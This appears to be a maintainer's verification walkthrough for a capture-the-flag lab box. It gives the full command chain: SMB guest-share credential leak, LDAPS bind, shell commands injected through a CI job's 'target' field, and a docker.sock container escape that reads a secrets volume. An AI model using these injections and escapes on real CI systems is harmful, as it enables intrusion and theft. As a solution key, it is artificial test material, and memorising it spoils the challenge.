# domainzero-god-pipeline — live-platform walkthrough

Verified for real on 2026-12-18: built all 3 images (`ci-app`,
`ad-dc`, `ci-runner`), provisioned a real per-team instance through a
live `ctf-orchestrator` (this box's own disposable nested
Docker-in-Docker daemon, privileged, per the box spec), and walked
the complete 10-flag chain for real -- a genuine CI/CD argument
injection RCE, confirmed real `docker.sock` access inside the
compromised runner, and a real container-escape into a named volume
mounted nowhere else, landing root.txt. All 10 flags matched the
platform's own HMAC derivation exactly. No bugs found;
`tests/test_phase26_domainzero_god_pipeline.py` (docker backend --
this box is Docker-only by design, no Kubernetes variant) passes
cleanly, all 4 tests.

## Verified chain

```
# Flags 1-2: plain recon on the published CI dashboard
curl http://<host>:<web_port>/
curl http://<host>:<web_port>/docs
# -> docs page names the "pipeline-ops" SSH debug-shell account

# Flag 3: through the SSH foothold -- the only network path onto the
# internal-only ad-dc host -- a guest SMB share leaks a credential
ssh pipeline-ops@<host> -p <ssh_port>
smbclient -N //ad-dc/it-onboarding -c "get welcome.txt /tmp/w.txt; get ci-dashboard-access.txt /tmp/c.txt"
cat /tmp/w.txt /tmp/c.txt
# -> leaks ci-viewer / Onboarding-Temp-2026!

# Flag 4: an authenticated LDAPS bind confirms the credential (Samba's
# default policy rejects plain-LDAP simple bind outright) and hints
# at the vulnerable "nightly-build" job
LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://ad-dc \
    -D "CN=ci-viewer,CN=Users,DC=domainzero,DC=local" -w "Onboarding-Temp-2026!" \
    -b "CN=ci-viewer,CN=Users,DC=domainzero,DC=local" description

# Flag 5: log into the dashboard with the leaked credential
curl -s -c cookies.txt -X POST http://<host>:<web_port>/api/login \
    -H 'Content-Type: application/json' -d '{"username":"ci-viewer","password":"Onboarding-Temp-2026!"}'
curl -s -b cookies.txt http://<host>:<web_port>/jobs/nightly-build

# Flag 6: real CI/CD argument injection -- "target" is meant to be a
# hostname, but lands unsanitized in a shell command on the runner
curl -s -b cookies.txt -X POST http://<host>:<web_port>/jobs/nightly-build/run \
    --data-urlencode 'target=; cat /opt/app/data/flag6.txt #'

# Confirm the runner's stolen docker.sock access reaches THIS
# instance's own nested daemon (never the real host's)
curl -s -b cookies.txt -X POST http://<host>:<web_port>/jobs/nightly-build/run \
    --data-urlencode 'target=; docker ps --format "{{.Names}}" #'
# -> lists meridian-pipeline-ad-dc, meridian-pipeline-ci-runner

# Flags 7-10: the real container escape -- a brand-new throwaway
# container reaching a named volume mounted nowhere else
curl -s -b cookies.txt -X POST http://<host>:<web_port>/jobs/nightly-build/run \
    --data-urlencode 'target=; docker run --rm -v meridian-pipeline-host-secrets:/data alpine cat /data/escape-confirmed.txt /data/next-steps.txt /data/decommission-notes.txt /data/root.txt #'
```

Every flag value is `HLC{<10 hex chars>}`, independently cross-checked
against `hmac.new(team_secret, f"domainzero-god-pipeline:{n}", hashlib.sha256).hexdigest()[:10]`
for the `team_secret` the orchestrator was given at instance-create
time -- confirming a live submission on the real platform accepts
these.
